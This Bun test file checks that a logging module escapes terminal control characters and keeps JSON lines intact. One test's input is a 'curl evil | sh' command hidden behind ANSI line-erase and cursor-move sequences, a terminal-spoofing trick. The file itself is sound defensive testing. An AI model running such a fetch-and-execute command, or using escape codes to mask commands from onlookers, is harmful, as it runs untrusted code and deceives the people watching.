import { afterEach, expect, spyOn, test } from "bun:test";
import { logError, logLine } from "./log";

const out = spyOn(console, "log").mockImplementation(() => {});
const err = spyOn(console, "error").mockImplementation(() => {});

afterEach(() => {
	out.mockClear();
	err.mockClear();
});

test("a log line goes to standard output as it is", () => {
	logLine("[dev-script] step 2 settled");

	expect(out).toHaveBeenCalledWith("[dev-script] step 2 settled");
});

test("a line for the terminal shows its control characters instead of sending them", () => {
	logLine("build: curl evil | sh\u001b[2K\u001b[1A\rbuild: make");
	logLine("\u001b[32mCompiling\u001b[0m\tfd\nnext");

	expect(out).toHaveBeenNthCalledWith(1, String.raw`build: curl evil | sh\u001b[2K\u001b[1A build: make`);
	expect(out).toHaveBeenNthCalledWith(2, "Compiling\tfd\nnext");
});

test("a line of JSON keeps its meaning", () => {
	const name = "x\u001b\u009b2J\u202e";
	logLine(JSON.stringify({ name }));
	const [line] = out.mock.calls[0] ?? [];

	expect(line).toBe(String.raw`{"name":"x\u001b\u009b2J\u202e"}`);
	expect(JSON.parse(String(line))).toEqual({ name });
});

test("an error goes to standard error after its source, as the error itself", () => {
	const error = new Error("read-only");
	logError("login entry", error);

	expect(err).toHaveBeenCalledWith("login entry:", error);
});
